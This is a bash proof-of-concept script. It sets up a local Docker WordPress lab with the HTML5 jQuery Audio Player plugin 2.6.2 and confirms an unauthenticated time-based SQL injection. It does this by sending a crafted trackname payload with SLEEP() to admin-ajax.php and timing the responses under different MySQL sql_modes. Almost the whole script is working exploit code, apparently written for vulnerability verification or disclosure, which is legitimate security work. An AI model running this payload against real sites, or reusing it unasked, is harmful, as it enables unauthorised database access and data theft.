#!/usr/bin/env bash
set -euo pipefail

LAB="/tmp/wp-lab-html5"
SITE="http://127.0.0.1:7002"
PLUGIN_VERSION="2.6.2"
DEFAULT_MODE="ONLY_FULL_GROUP_BY,STRICT_TRANS_TABLES,NO_ZERO_IN_DATE,NO_ZERO_DATE,ERROR_FOR_DIVISION_BY_ZERO,NO_ENGINE_SUBSTITUTION"
NBE_MODE="$DEFAULT_MODE,NO_BACKSLASH_ESCAPES"

mkdir -p "$LAB"
cd "$LAB"

echo "==> 1. Writing docker-compose.yml"
cat > docker-compose.yml <<'EOF'
services:
  db:
    image: mysql:8.0
    environment:
      MYSQL_ROOT_PASSWORD: root
      MYSQL_DATABASE: wordpress
      MYSQL_USER: wp
      MYSQL_PASSWORD: wp
    volumes:
      - db:/var/lib/mysql

  wordpress:
    image: wordpress:6.7-php8.2-apache
    depends_on:
      - db
    ports:
      - "127.0.0.1:7002:80"
    environment:
      WORDPRESS_DB_HOST: db
      WORDPRESS_DB_USER: wp
      WORDPRESS_DB_PASSWORD: wp
      WORDPRESS_DB_NAME: wordpress

volumes:
  db:
EOF

echo "==> 2. Starting stack from clean state"
docker compose down -v
docker compose up -d

echo "==> 3. Waiting for database"
for i in $(seq 1 60); do
  if docker compose exec -T db mysqladmin ping -h localhost -uwp -pwp --silent >/dev/null 2>&1; then
    break
  fi
  sleep 2
  if [ "$i" -eq 60 ]; then echo "database never came up"; exit 1; fi
done
sleep 5

echo "==> 4. Installing WP-CLI in the container"
docker compose exec -T wordpress bash -c 'curl -sO https://raw.githubusercontent.com/wp-cli/builds/gh-pages/phar/wp-cli.phar && mv wp-cli.phar /usr/local/bin/wp && chmod +x /usr/local/bin/wp' < /dev/null

echo "==> 5. Installing WordPress"
for i in 1 2 3 4 5; do
  if docker compose exec -T wordpress wp core install --url="$SITE" --title=Lab \
      --admin_user=admin --admin_password='AdminPass!2026' --admin_email=admin@lab.test \
      --skip-email --path=/var/www/html --allow-root < /dev/null; then
    break
  fi
  sleep 5
  if [ "$i" -eq 5 ]; then echo "core install failed"; exit 1; fi
done

echo "==> 6. Installing HTML5 jQuery Audio Player $PLUGIN_VERSION"
docker compose exec -T wordpress wp plugin install html5-jquery-audio-player --version="$PLUGIN_VERSION" --activate --path=/var/www/html --allow-root < /dev/null
docker compose exec -T wordpress wp plugin is-active html5-jquery-audio-player --path=/var/www/html --allow-root < /dev/null || { echo "html5 plugin not active"; exit 1; }

echo "==> 7. Inserting test track row"
docker compose exec -T wordpress wp eval 'global $wpdb; $t = $wpdb->prefix."hmp_playlist"; $wpdb->delete($t, array("title"=>"testsong")); $wpdb->insert($t, array("title"=>"testsong","total_votes"=>0,"rating"=>0)); echo "rows: ".$wpdb->get_var("SELECT COUNT(*) FROM $t");' --path=/var/www/html --allow-root < /dev/null

# req <trackname>  -> prints "HTTP_CODE TIME_SECONDS", body saved to $LAB/body.txt
req() {
  curl -s -o "$LAB/body.txt" -w "%{http_code} %{time_total}" \
    --data-urlencode "action=my_special_ajax_call5" \
    --data-urlencode "rating=1" \
    --data-urlencode "trackname=$1" \
    "$SITE/wp-admin/admin-ajax.php"
}

set_mode() {
  docker compose exec -T db mysql -uroot -proot -e "SET GLOBAL sql_mode='$1';" < /dev/null 2>/dev/null
  docker compose exec -T db mysql -uroot -proot -N -e "SELECT @@GLOBAL.sql_mode;" < /dev/null 2>/dev/null
}

echo "==> 8. Baseline (unauthenticated, normal track name)"
read -r CODE TIME <<< "$(req 'testsong')"
echo "baseline: HTTP $CODE, ${TIME}s, body: $(cat "$LAB/body.txt")"

echo "==> 9. Default sql_mode: magic quotes should block the payload"
echo "mode: $(set_mode "$DEFAULT_MODE")"
read -r CODE TIME <<< "$(req "testsong' OR SLEEP(3)-- -")"
echo "payload under default mode: HTTP $CODE, ${TIME}s"
awk "BEGIN{exit !($TIME < 1)}" || { echo "unexpected delay under default mode"; exit 1; }
echo "blocked under default sql_mode: OK"

echo "==> 10. NO_BACKSLASH_ESCAPES: control with SLEEP(0)"
echo "mode: $(set_mode "$NBE_MODE")"
read -r CODE TIME <<< "$(req "testsong' OR SLEEP(0)-- -")"
echo "control SLEEP(0): HTTP $CODE, ${TIME}s"
awk "BEGIN{exit !($TIME < 1)}" || { echo "control was slow; inconclusive"; exit 1; }

echo "==> 11. NO_BACKSLASH_ESCAPES: injected SLEEP(3)"
read -r CODE TIME <<< "$(req "testsong' OR SLEEP(3)-- -")"
echo "injected SLEEP(3): HTTP $CODE, ${TIME}s"
awk "BEGIN{exit !($TIME >= 2.5)}" || { echo "no delay observed"; exit 1; }

echo "RESULT: unauthenticated time-based SQL injection in html5-jquery-audio-player $PLUGIN_VERSION. The plugin does not use `esc_sql()`"
